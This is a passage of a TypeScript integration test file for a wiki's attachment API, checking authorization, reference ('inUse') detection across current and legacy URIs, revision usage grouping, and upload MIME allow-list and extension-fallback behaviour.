import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { UPLOAD_ALLOWED_MIME, UPLOAD_MIME_ALIASES } from '@crowi/api-contract';
import { Types } from 'mongoose';
import type { AttachmentPlan } from 'src/service/import/plan-types';
import { captureQueries, collectionOf } from 'src/test/authorization-fixtures';
import { TestImportRun, testAttachmentEntry, testBundle, writeTestBlob } from 'src/test/import-fixtures';
import { app, crowi, uploadRoot } from 'src/test/setup';
import {
  bearerAuthHeaders as authHeaders,
  cookieAuthHeaders as cookieHeaders,
  createPageViaApi,
  createTestUser,
  createWideJpeg,
  unsizedStream,
} from 'src/test/test-helpers';
import * as imageDisplayDerivative from 'src/util/image-display-derivative';
import { createJwtUtil } from 'src/util/jwt';
import { UPLOAD_MAX_BYTES_DEFAULT } from 'src/util/upload-limit';
import request from 'supertest';

import { PROFILE_PICTURE_ALLOWED_MIME, PROFILE_PICTURE_MAX_BYTES, UPLOAD_EXT_TO_MIME } from './attachment';

const cleanupPathPrefix = async (prefix: string) => {
  const Page = crowi.model('Page');
  const Revision = crowi.model('Revision');
  const Attachment = crowi.model('Attachment');
  const filter = { path: { $regex: `^${prefix}` } };
  const pages = await Page.find(filter).select('_id').lean();
  const pageIds = pages.map((p: { _id: Types.ObjectId }) => p._id);
  await Promise.all([Page.deleteMany(filter), Revision.deleteMany(filter), Attachment.deleteMany({ page: { $in: pageIds } })]);
};

describe('Routes /api attachments (Hono)', () => {
  const PATH_PREFIX = '/hono-attachment-test/';
  let accessToken: string;
  let otherAccessToken: string;
  let adminAccessToken: string;
  let userId: string;

  // A 1x1 transparent PNG (decoded from base64). Small enough to ship inline
  // and recognisable as a valid image by anything that only sniffs the magic
  // header.
  const pngBuffer = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkAAIAAAoAAv/lxKUAAAAASUVORK5CYII=', 'base64');

  // The placeholder image shipped at `packages/api/public/images/file-not-found.png`,
  // shared by both `GET /attachments/:id` and `GET /attachments/:id/original`
  // placeholder-fallback assertions below.
  let fileNotFoundImage: Buffer;

  // Buffer the raw response bytes so placeholder/image assertions can compare
  // the streamed body directly. Shared by both raw-stream describe blocks below.
  const bufferParser = (response: NodeJS.ReadableStream, callback: (err: Error | null, body: Buffer) => void) => {
    const chunks: Buffer[] = [];
    response.on('data', (chunk: Buffer) => chunks.push(chunk));
    response.on('end', () => callback(null, Buffer.concat(chunks)));
    response.on('error', (err) => callback(err, Buffer.alloc(0)));
  };

  beforeAll(async () => {
    // `crowi` is not booted at module-eval time, so read it lazily here.
    fileNotFoundImage = fs.readFileSync(path.resolve(crowi.publicDir, 'images', 'file-not-found.png'));

    const owner = await createTestUser({
      name: 'Attach Owner',
      username: 'attachOwner',
      email: 'attach-owner@example.com',
    });
    accessToken = owner.accessToken;
    userId = owner.user._id.toString();

    const other = await createTestUser({
      name: 'Attach Other',
      username: 'attachOther',
      email: 'attach-other@example.com',
    });
    otherAccessToken = other.accessToken;

    const admin = await createTestUser({
      name: 'Attach Admin',
      username: 'attachAdmin',
      email: 'attach-admin@example.com',
      admin: true,
    });
    adminAccessToken = admin.accessToken;
  });

  afterEach(() => cleanupPathPrefix(PATH_PREFIX));

  describe('GET /api/pages/:pageId/attachments (list)', () => {
    it('returns 401 without auth', async () => {
      const res = await request(app).get('/api/pages/000000000000000000000000/attachments');
      expect(res.status).toBe(401);
      expect(res.body.error.code).toBe('AUTHENTICATION_REQUIRED');
    });

    it('returns 400 when pageId is malformed', async () => {
      const res = await request(app).get('/api/pages/not-an-objectid/attachments').set(authHeaders(accessToken));
      expect(res.status).toBe(400);
      expect(res.body.error.code).toBe('INVALID_PAGE_ID');
    });

    describe('returns 404 when the user has no grant on the page', () => {
      it('P-1 のmetadata / usage / raw・original・download streamの認可と応答維持', async () => {
        const ownerCreate = await createPageViaApi(accessToken, `${PATH_PREFIX}private-list`, '# secret', 4 /* GRANT_OWNER */);
        const res = await request(app).get(`/api/pages/${ownerCreate._id}/attachments`).set(authHeaders(otherAccessToken));
        expect(res.status).toBe(404);
        expect(res.body.error.code).toBe('PAGE_NOT_FOUND');
      });
    });

    it('returns an empty list for a public page with no attachments', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}empty-list`, '# nope');
      const res = await request(app).get(`/api/pages/${page._id}/attachments`).set(authHeaders(accessToken));
      expect(res.status).toBe(200);
      expect(res.body.attachments).toEqual([]);
    });
  });

  describe('GET /api/pages/:pageId/attachments — inUse detection (Phase 7)', () => {
    /** Upload a PNG to a page and return its attachment id. */
    const uploadTo = async (pageId: string) => {
      const res = await request(app)
        .post(`/api/pages/${pageId}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(res.status).toBe(200);
      return res.body.attachment._id as string;
    };

    /**
     * Overwrite the page's latest revision body in-place so the
     * `listAttachments` body scan sees it. We mutate the Revision document
     * directly rather than going through `updatePage` so the test does not
     * depend on the editor's optimistic-concurrency `revision_id` handshake.
     */
    const setBody = async (pageId: string, body: string) => {
      const Page = crowi.model('Page');
      const Revision = crowi.model('Revision');
      const page = await Page.findById(pageId);
      if (!page) throw new Error(`page ${pageId} not found`);
      await Revision.updateOne({ _id: page.revision }, { $set: { body } });
    };

    const listOf = async (pageId: string) => {
      const res = await request(app).get(`/api/pages/${pageId}/attachments`).set(authHeaders(accessToken));
      expect(res.status).toBe(200);
      return res.body.attachments as Array<{ _id: string; inUse: boolean }>;
    };

    it('marks an attachment inUse when the latest revision body references its current /api/attachments/<id> URI', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}inuse-new-uri`, '# placeholder');
      const id = await uploadTo(page._id);
      await setBody(page._id, `# doc\n\n![pixel](/api/attachments/${id})\n`);

      const attachments = await listOf(page._id);
      const target = attachments.find((a) => a._id === id);
      expect(target?.inUse).toBe(true);
    });

    it('marks an attachment NOT inUse when the latest revision body does not reference it', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}inuse-unref`, '# placeholder');
      const id = await uploadTo(page._id);
      await setBody(page._id, '# doc with no attachment references\n');

      const attachments = await listOf(page._id);
      const target = attachments.find((a) => a._id === id);
      expect(target?.inUse).toBe(false);
    });

    it('marks an attachment inUse when referenced via the legacy /files/<id> URI', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}inuse-legacy-uri`, '# placeholder');
      const id = await uploadTo(page._id);
      await setBody(page._id, `# doc\n\n![legacy](/files/${id})\n`);

      const attachments = await listOf(page._id);
      const target = attachments.find((a) => a._id === id);
      expect(target?.inUse).toBe(true);
    });

    // Regression (dual-accept, spec §5.2): a body persisted before the
    // /api/v2 -> /api cutover still carries the OLD /api/v2/attachments/<id>
    // form. Dropping this alternative from ATTACHMENT_URI_RE would flip such
    // an attachment to inUse: false, hiding it from the footer list and
    // exposing a delete affordance for something still referenced by the
    // current revision.
    it('marks an attachment inUse when referenced via the legacy (pre-cutover) /api/v2/attachments/<id> URI', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}inuse-legacy-v2-uri`, '# placeholder');
      const id = await uploadTo(page._id);
      await setBody(page._id, `# doc\n\n![pixel](/api/v2/attachments/${id})\n`);

      const attachments = await listOf(page._id);
      const target = attachments.find((a) => a._id === id);
      expect(target?.inUse).toBe(true);
    });

    // Regression: the `/original` suffix API responses embed (`originalUrl`,
    // `${fileUrl}/original`) may be copy-pasted into a body verbatim.
    // ATTACHMENT_URI_RE has no trailing anchor, so it still matches the id
    // regardless of what (if anything) follows it.
    it('marks an attachment inUse when referenced via the legacy .../original suffix form', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}inuse-legacy-original`, '# placeholder');
      const id = await uploadTo(page._id);
      await setBody(page._id, `# doc\n\n![pixel](/api/v2/attachments/${id}/original)\n`);

      const attachments = await listOf(page._id);
      const target = attachments.find((a) => a._id === id);
      expect(target?.inUse).toBe(true);
    });

    it('falls back to inUse=true for every attachment when the latest revision body is empty', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}inuse-empty-body`, '# placeholder');
      const id = await uploadTo(page._id);
      await setBody(page._id, '');

      const attachments = await listOf(page._id);
      const target = attachments.find((a) => a._id === id);
      expect(target?.inUse).toBe(true);
    });

    it('AC-SC-14 (RFC-0020 §1): an artifact latest revision never scans for attachment references, even when the body textually contains a matching URI', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}inuse-artifact`, '# placeholder');
      const id = await uploadTo(page._id);
      const Page = crowi.model('Page');
      const Revision = crowi.model('Revision');
      const stored = await Page.findById(page._id);
      await Revision.updateOne({ _id: stored?.revision }, { $set: { body: `<img src="/api/attachments/${id}">`, contentType: 'artifact' } });
      await Page.updateOne({ _id: page._id }, { $set: { contentType: 'artifact' } });

      const attachments = await listOf(page._id);
      const target = attachments.find((a) => a._id === id);
      expect(target?.inUse).toBe(false);
    });

    it('RFC-0020 §1: a missing-kind (legacy, pre-migration) latest revision is still scanned as Markdown', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}inuse-missing-kind`, '# placeholder');
      const id = await uploadTo(page._id);
      await setBody(page._id, `# doc\n\n![pixel](/api/attachments/${id})\n`);
      const Page = crowi.model('Page');
      const Revision = crowi.model('Revision');
      const stored = await Page.findById(page._id);
      await Revision.updateOne({ _id: stored?.revision }, { $unset: { contentType: '' } });
      await Page.updateOne({ _id: page._id }, { $unset: { contentType: '' } });

      const attachments = await listOf(page._id);
      const target = attachments.find((a) => a._id === id);
      expect(target?.inUse).toBe(true);
    });

    it('counts an embedded artifact line as a reference (the usage view lists it as in use)', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}inuse-embedded-artifact`, '# placeholder');
      const id = await uploadTo(page._id);
      await setBody(page._id, `# doc\n\n[widget](/api/attachments/${id}#crowi-artifact)\n`);

      const usage = await request(app).get(`/api/pages/${page._id}/attachments/usage`).set(authHeaders(accessToken));
      expect(usage.status).toBe(200);
      expect(usage.body.latest.map((a: { _id: string; inUse: boolean }) => [a._id, a.inUse])).toEqual([[id, true]]);
    });

    it('reports inUse=false on the addAttachment (upload) response — a fresh upload is not yet referenced', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}inuse-upload-resp`, '# x');
      const res = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(res.status).toBe(200);
      expect(res.body.attachment.inUse).toBe(false);
    });
  });

  describe('GET /api/pages/:pageId/attachments/usage (Phase 8)', () => {
    /** Upload a PNG to a page and return its attachment id. */
    const uploadTo = async (pageId: string) => {
      const res = await request(app)
        .post(`/api/pages/${pageId}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(res.status).toBe(200);
      return res.body.attachment._id as string;
    };

    /** Overwrite the page's latest revision body in-place. */
    const setLatestBody = async (pageId: string, body: string) => {
      const Page = crowi.model('Page');
      const Revision = crowi.model('Revision');
      const page = await Page.findById(pageId);
      if (!page) throw new Error(`page ${pageId} not found`);
      await Revision.updateOne({ _id: page.revision }, { $set: { body } });
    };

    /**
     * Insert a standalone past revision for the page's path with an explicit
     * `createdAt` so it sorts before the latest revision. It is NOT linked
     * to `page.revision`, so the usage handler treats it as a past revision.
     *
     * DC-5 (`feature-revision-page-ref`): `pageId` is required and stamped
     * onto `page` — the usage handler now resolves by the immutable `page`
     * id (`hono/handlers/attachment.ts`), not `path`, so a revision seeded
     * without it would be invisible to `usageOf` regardless of `pagePath`
     * matching. Pass `null` explicitly to simulate a legacy/orphan row that
     * predates the backfill (no `page` set) for the path-reuse regression
     * test below.
     */
    const addPastRevision = async (pageId: string | null, pagePath: string, body: string, createdAt: Date) => {
      const Revision = crowi.model('Revision');
      const [rev] = await Revision.create([
        {
          path: pagePath,
          ...(pageId !== null ? { page: new Types.ObjectId(pageId) } : {}),
          body,
          format: 'markdown',
          author: new Types.ObjectId(userId),
          createdAt,
        },
      ]);
      return rev._id.toString() as string;
    };

    const markRevision = (id: string, fields: Record<string, unknown>) =>
      crowi.model('Revision').collection.updateOne({ _id: new Types.ObjectId(id) }, { $set: fields });

    const usageOf = async (pageId: string) => {
      const res = await request(app).get(`/api/pages/${pageId}/attachments/usage`).set(authHeaders(accessToken));
      expect(res.status).toBe(200);
      return res.body as {
        pagePath: string;
        latest: Array<{ _id: string }>;
        past: Array<{ attachment: { _id: string }; referencingRevisions: Array<{ revisionId: string; createdAt: string }> }>;
      };
    };

    it('returns 401 without auth', async () => {
      const res = await request(app).get('/api/pages/000000000000000000000000/attachments/usage');
      expect(res.status).toBe(401);
      expect(res.body.error.code).toBe('AUTHENTICATION_REQUIRED');
    });

    it('returns 400 when pageId is malformed', async () => {
      const res = await request(app).get('/api/pages/not-an-objectid/attachments/usage').set(authHeaders(accessToken));
      expect(res.status).toBe(400);
      expect(res.body.error.code).toBe('INVALID_PAGE_ID');
    });

    describe('returns 404 when the user has no grant on the page', () => {
      it('P-1 のmetadata / usage / raw・original・download streamの認可と応答維持', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}usage-private`, '# secret', 4 /* GRANT_OWNER */);
        await addPastRevision(page._id, `${PATH_PREFIX}usage-private`, '# older', new Date(Date.now() - 60_000)).then((id) =>
          markRevision(id, { dateKnown: false }),
        );
        const res = await request(app).get(`/api/pages/${page._id}/attachments/usage`).set(authHeaders(otherAccessToken));
        expect(res.status).toBe(404);
        expect(res.body.error.code).toBe('PAGE_NOT_FOUND');
        expect(JSON.stringify(res.body)).not.toContain('dateKnown');
      });
    });

    it('puts an attachment referenced by the latest revision in the latest group', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}usage-latest`, '# placeholder');
      const id = await uploadTo(page._id);
      await setLatestBody(page._id, `# doc\n\n![pixel](/api/v2/attachments/${id})\n`);

      const usage = await usageOf(page._id);
      expect(usage.pagePath).toBe(`${PATH_PREFIX}usage-latest`);
      expect(usage.latest.map((a) => a._id)).toContain(id);
      expect(usage.past.map((p) => p.attachment._id)).not.toContain(id);
    });

    it('puts a past-only attachment in the past group with its referencing revisions', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}usage-past`, '# placeholder');
      const id = await uploadTo(page._id);
      // Latest revision does NOT reference it.
      await setLatestBody(page._id, '# doc with no references\n');
      // One past revision references it.
      const pastRevId = await addPastRevision(
        page._id,
        `${PATH_PREFIX}usage-past`,
        `# old\n\n![p](/api/v2/attachments/${id})\n`,
        new Date(Date.now() - 60_000),
      );

      const usage = await usageOf(page._id);
      expect(usage.latest.map((a) => a._id)).not.toContain(id);
      const entry = usage.past.find((p) => p.attachment._id === id);
      expect(entry).toBeDefined();
      expect(entry?.referencingRevisions.map((r) => r.revisionId)).toEqual([pastRevId]);
    });

    it('lists multiple referencing revisions for an attachment used by several past revisions', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}usage-multi`, '# placeholder');
      const id = await uploadTo(page._id);
      await setLatestBody(page._id, '# latest, unrelated\n');
      const older = await addPastRevision(page._id, `${PATH_PREFIX}usage-multi`, `# v1\n\n![p](/files/${id})\n`, new Date(Date.now() - 120_000));
      const newer = await addPastRevision(page._id, `${PATH_PREFIX}usage-multi`, `# v2\n\n![p](/api/v2/attachments/${id})\n`, new Date(Date.now() - 60_000));

      const usage = await usageOf(page._id);
      const entry = usage.past.find((p) => p.attachment._id === id);
      expect(entry).toBeDefined();
      // Newest-first ordering from the handler's sort.
      expect(entry?.referencingRevisions.map((r) => r.revisionId)).toEqual([newer, older]);
    });

    it('orders referencing revisions by record number, keeps the current one by the pointer and carries an unknown date', async () => {
      const path = `${PATH_PREFIX}usage-record-order`;
      const page = await createPageViaApi(accessToken, path, '# placeholder');
      const pastOnly = await uploadTo(page._id);
      const currentOnly = await uploadTo(page._id);
      await setLatestBody(page._id, `# latest\n\n![p](/files/${currentOnly})\n`);
      const currentRevisionId = String((await crowi.model('Page').findById(page._id).lean())?.revision);
      const lower = await addPastRevision(page._id, path, `![p](/files/${pastOnly})`, new Date(Date.now() - 60_000));
      const higher = await addPastRevision(page._id, path, `![p](/files/${pastOnly})`, new Date(Date.now() - 120_000));
      await markRevision(lower, { historySequence: 2 });
      await markRevision(higher, { historySequence: 3, dateKnown: false });
      await markRevision(currentRevisionId, { historySequence: 4, createdAt: new Date(Date.now() - 180_000) });

      const usage = await usageOf(page._id);

      expect(usage.latest.map((a) => a._id)).toEqual([currentOnly]);
      const refs = usage.past.find((p) => p.attachment._id === pastOnly)?.referencingRevisions;
      expect(refs?.map((r) => r.revisionId)).toEqual([higher, lower]);
      expect(refs?.[0]).toMatchObject({ dateKnown: false });
      expect(refs?.[1]).not.toHaveProperty('dateKnown');
    });

    it('puts an orphan attachment (referenced by no revision) in the past group with empty referencingRevisions', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}usage-orphan`, '# placeholder');
      const id = await uploadTo(page._id);
      await setLatestBody(page._id, '# nothing references the file\n');

      const usage = await usageOf(page._id);
      expect(usage.latest.map((a) => a._id)).not.toContain(id);
      const entry = usage.past.find((p) => p.attachment._id === id);
      expect(entry).toBeDefined();
      expect(entry?.referencingRevisions).toEqual([]);
    });

    it('DC-5 regression: does not mix a stranded legacy revision’s metadata into a different page’s usage after a path is reused', async () => {
      const path = `${PATH_PREFIX}usage-path-reuse`;

      // Page B currently owns `path`. A stray legacy revision also sits at
      // this same path string — a stranded row from a PRIOR (now-gone)
      // occupant (standard-lifecycle deviation; no `page` ref, exactly the
      // shape `revision-page-ref-backfill` reports as an unresolved
      // orphan). Its `createdAt` predates B's own revisions.
      const pageB = await createPageViaApi(accessToken, path, '# placeholder B');
      const idB = await uploadTo(pageB._id);
      // B's own latest revision does NOT reference idB, so any
      // `referencingRevisions` entry for it must come from elsewhere.
      await setLatestBody(pageB._id, '# page B body, no references\n');
      const strayRevId = await addPastRevision(null, path, `# stray legacy body\n\n![p](/api/v2/attachments/${idB})\n`, new Date(Date.now() - 120_000));

      const usage = await usageOf(pageB._id);
      const entry = usage.past.find((p) => p.attachment._id === idB);
      expect(entry).toBeDefined();
      // Pre-fix, `Revision.find({ path: page.path })` would have pulled the
      // stray revision into the scan (it shares `path`, not `page`) and
      // attributed its body-reference to page B's usage response —
      // mixing in a revisionId/createdAt/author that has nothing to do
      // with page B's own history.
      expect(entry?.referencingRevisions).toEqual([]);
      expect(entry?.referencingRevisions.some((r) => r.revisionId === strayRevId)).toBe(false);
    });

    it('answers the usage of current, past and deleted-author revisions in full', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}usage-authors`, '# placeholder');
      const idLatest = await uploadTo(page._id);
      const idPast = await uploadTo(page._id);
      const User = crowi.model('User');
      const Revision = crowi.model('Revision');
      const gone = await createTestUser({ name: 'Usage Gone', username: 'honoUsageGone', email: 'hono-usage-gone@example.com' });
      await setLatestBody(page._id, `![a](/files/${idLatest})\n`);
      const own = new Date(Date.now() - 180_000);
      const goneAt = new Date(Date.now() - 120_000);
      const unknownAt = new Date(Date.now() - 60_000);
      const ownId = await addPastRevision(page._id, `${PATH_PREFIX}usage-authors`, `![p](/files/${idPast})`, own);
      const goneRevisionId = await addPastRevision(page._id, `${PATH_PREFIX}usage-authors`, `![p](/files/${idPast})`, goneAt);
      const unknownRevisionId = await addPastRevision(page._id, `${PATH_PREFIX}usage-authors`, `![p](/files/${idPast})`, unknownAt);
      await Revision.collection.updateOne({ _id: new Types.ObjectId(goneRevisionId) }, { $set: { author: gone.user._id } });
      await Revision.collection.updateOne({ _id: new Types.ObjectId(unknownRevisionId) }, { $set: { author: new Types.ObjectId() } });
      await User.collection.updateOne({ _id: gone.user._id }, { $set: { status: User.STATUS_DELETED } });
      try {
        const usage = (await usageOf(page._id)) as unknown as {
          latest: Array<{ _id: string; inUse: boolean }>;
          past: Array<{ attachment: { _id: string }; referencingRevisions: Array<{ revisionId: string; createdAt: string; author: Record<string, unknown> }> }>;
        };

        expect(usage.latest.map((a) => [a._id, a.inUse])).toEqual([[idLatest, true]]);
        const refs = usage.past.find((p) => p.attachment._id === idPast)!.referencingRevisions;
        expect(refs.map((r) => [r.revisionId, r.createdAt])).toEqual([
          [unknownRevisionId, unknownAt.toISOString()],
          [goneRevisionId, goneAt.toISOString()],
          [ownId, own.toISOString()],
        ]);
        expect(refs[0].author).toMatchObject({ _id: '', username: '' });
        expect(refs[1].author).toMatchObject({ _id: String(gone.user._id), username: '', name: '', email: '', deleted: true });
        const stored = (await User.findById(userId))!;
        expect(refs[2].author).toMatchObject({ _id: userId, username: stored.username, name: stored.name, email: stored.email });
      } finally {
        await User.collection.deleteOne({ _id: gone.user._id });
      }
    });

    it('AC-SC-14 (RFC-0020 §1): an artifact latest revision contributes no latest reference, and an artifact past revision contributes no referencingRevisions entry', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}usage-artifact`, '# placeholder');
      const idLatest = await uploadTo(page._id);
      const idPast = await uploadTo(page._id);
      const Page = crowi.model('Page');
      const Revision = crowi.model('Revision');
      const stored = await Page.findById(page._id);
      await Revision.updateOne({ _id: stored?.revision }, { $set: { body: `<img src="/api/attachments/${idLatest}">`, contentType: 'artifact' } });
      await Page.updateOne({ _id: page._id }, { $set: { contentType: 'artifact' } });

      await Revision.create([
        {
          path: `${PATH_PREFIX}usage-artifact`,
          page: new Types.ObjectId(page._id),
          body: `<img src="/api/attachments/${idPast}">`,
          contentType: 'artifact',
          author: new Types.ObjectId(userId),
          createdAt: new Date(Date.now() - 60_000),
        },
      ]);

      const usage = await usageOf(page._id);
      expect(usage.latest.map((a) => a._id)).not.toContain(idLatest);
      const pastEntry = usage.past.find((p) => p.attachment._id === idPast);
      expect(pastEntry?.referencingRevisions).toEqual([]);
    });

    it('RFC-0020 §1: a missing-kind (legacy, pre-migration) latest revision still contributes a latest reference', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}usage-missing-kind`, '# placeholder');
      const id = await uploadTo(page._id);
      const Page = crowi.model('Page');
      const Revision = crowi.model('Revision');
      const stored = await Page.findById(page._id);
      await Revision.updateOne({ _id: stored?.revision }, { $set: { body: `<img src="/api/attachments/${id}">` }, $unset: { contentType: '' } });
      await Page.updateOne({ _id: page._id }, { $unset: { contentType: '' } });

      const usage = await usageOf(page._id);
      expect(usage.latest.map((a) => a._id)).toContain(id);
    });
  });

  describe('POST /api/pages/:pageId/attachments (add)', () => {
    it('returns 401 without auth', async () => {
      const res = await request(app)
        .post('/api/pages/000000000000000000000000/attachments')
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(res.status).toBe(401);
      expect(res.body.error.code).toBe('AUTHENTICATION_REQUIRED');
    });

    it('returns 400 when no file is provided', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}no-file`, '# x');
      const res = await request(app).post(`/api/pages/${page._id}/attachments`).set(authHeaders(accessToken));
      expect(res.status).toBe(400);
      expect(res.body.error.code).toBe('FILE_MISSING');
    });

    it('returns 404 when the page does not exist', async () => {
      const res = await request(app)
        .post('/api/pages/000000000000000000000000/attachments')
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(res.status).toBe(404);
      expect(res.body.error.code).toBe('PAGE_NOT_FOUND');
    });

    it('uploads a file and returns the populated attachment', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}upload`, '# add');

      const res = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });

      expect(res.status).toBe(200);
      expect(res.body.attachment).toBeDefined();
      expect(res.body.attachment._id).toBeDefined();
      expect(res.body.attachment.page).toBe(page._id);
      expect(res.body.attachment.fileFormat).toBe('image/png');
      expect(res.body.attachment.originalName).toBe('pixel.png');
      expect(res.body.attachment.creator._id).toBe(userId);
      expect(res.body.attachment.url).toBe(`/api/attachments/${res.body.attachment._id}`);
      expect(res.body.url).toBe(res.body.attachment.url);

      // The Attachment row exists in the DB.
      const Attachment = crowi.model('Attachment');
      const stored = await Attachment.findById(res.body.attachment._id);
      expect(stored).not.toBeNull();
    });

    describe('feature-attachment-upload-policy — unified MIME policy applied to the general attach route', () => {
      // Before this feature this route had NO MIME check at all (the
      // allow-list only covered the editor's paste/dnd upload) — the
      // symptom that motivated the feature was exactly this: the SAME
      // file uploaded fine here while being rejected by drag-and-drop.

      it('returns 415 DISALLOWED_MIME for a type outside the unified upload allow-list', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}bad-mime`, '# add');
        const res = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', Buffer.from('MZ stub executable bytes'), { filename: 'virus.exe', contentType: 'application/x-msdownload' });

        expect(res.status).toBe(415);
        expect(res.body.error.code).toBe('DISALLOWED_MIME');
        // Same wording the editor upload endpoint (`/attachments/upload`)
        // uses for the same reason — AC "拒否時のエラーコードと文言が全経路で統一されている".
        expect(res.body.error.message).toBe('Files of type application/x-msdownload cannot be uploaded.');
      });

      it('accepts a .docx upload (a business document type the old narrow allow-lists rejected)', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}docx`, '# add');
        const res = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', Buffer.from('PK stub docx bytes'), {
            filename: 'report.docx',
            contentType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
          });

        expect(res.status).toBe(200);
        expect(res.body.attachment.fileFormat).toBe('application/vnd.openxmlformats-officedocument.wordprocessingml.document');
      });

      it('accepts a .xlsx upload', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}xlsx`, '# add');
        const res = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', Buffer.from('PK stub xlsx bytes'), {
            filename: 'sheet.xlsx',
            contentType: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
          });

        expect(res.status).toBe(200);
        expect(res.body.attachment.fileFormat).toBe('application/vnd.openxmlformats-officedocument.spreadsheetml.sheet');
      });

      it('accepts every media type the CLI (`attach add`) can declare — this route had no MIME check before this feature, so any type CLI could already send must keep working', async () => {
        // Literal copy of the unique MIME values in
        // `packages/cli/src/lib/media-type.ts`'s `EXT_TO_MEDIA_TYPE` (not a
        // cross-package import — `@crowi/api` does not depend on
        // `@crowi/cli`). Keep in sync if that map changes.
        const CLI_DECLARABLE_MIME = [
          'image/png',
          'image/jpeg',
          'image/gif',
          'image/webp',
          'image/bmp',
          'image/avif',
          'image/apng',
          'image/x-icon',
          'image/svg+xml',
          'application/pdf',
          'text/plain',
          'text/markdown',
          'text/csv',
          'application/json',
          'application/xml',
          'text/html',
          'application/msword',
          'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
          'application/vnd.ms-excel',
          'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
          'application/vnd.ms-powerpoint',
          'application/vnd.openxmlformats-officedocument.presentationml.presentation',
          'application/zip',
          'application/gzip',
          'application/x-tar',
          'audio/mpeg',
          'audio/wav',
          'video/mp4',
          'video/webm',
          'video/quicktime',
          // `DEFAULT_MEDIA_TYPE` — `mediaTypeForFilename` falls back to this for
          // an unknown/absent extension, so the CLI can declare it too.
          'application/octet-stream',
        ];
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}cli-types`, '# add');

        for (const [i, mimeType] of CLI_DECLARABLE_MIME.entries()) {
          const res = await request(app)
            .post(`/api/pages/${page._id}/attachments`)
            .set(authHeaders(accessToken))
            .attach('file', Buffer.from('stub bytes'), { filename: `cli-declared-${i}.bin`, contentType: mimeType });
          expect(res.status).toBe(200);
          expect(res.body.attachment.fileFormat).toBe(mimeType);
        }
      });
    });

    it('stores a file declared under another name of an allowed type (a WAV from Safari, a zip from Windows) as that type', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}mime-alias`, '# add');
      for (const [alias, canonical] of UPLOAD_MIME_ALIASES) {
        const res = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', Buffer.from('stub bytes'), { filename: 'file.bin', contentType: alias });
        expect({ alias, status: res.status, fileFormat: res.body.attachment?.fileFormat }).toEqual({ alias, status: 200, fileFormat: canonical });
      }
    });

    describe('feature-attachment-mime-fallback — server-side extension fallback for an undeclared MIME', () => {
      // AC-1: an `application/octet-stream` (undeclared) `pixel.png` is
      // backfilled to `image/png` in both the response and the stored row.
      it('backfills an octet-stream pixel.png to image/png in the response and the Attachment row', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}mime-fallback-png`, '# add');
        const res = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'application/octet-stream' });

        expect(res.status).toBe(200);
        expect(res.body.attachment.fileFormat).toBe('image/png');

        const Attachment = crowi.model('Attachment');
        const stored = await Attachment.findById(res.body.attachment._id);
        expect(stored?.fileFormat).toBe('image/png');
      });

      // AC-3: an explicit non-octet-stream declaration is never overridden by
      // the filename, even when it contradicts the extension.
      it('keeps an explicitly declared image/jpeg even though the filename says .png', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}mime-fallback-explicit`, '# add');
        const res = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
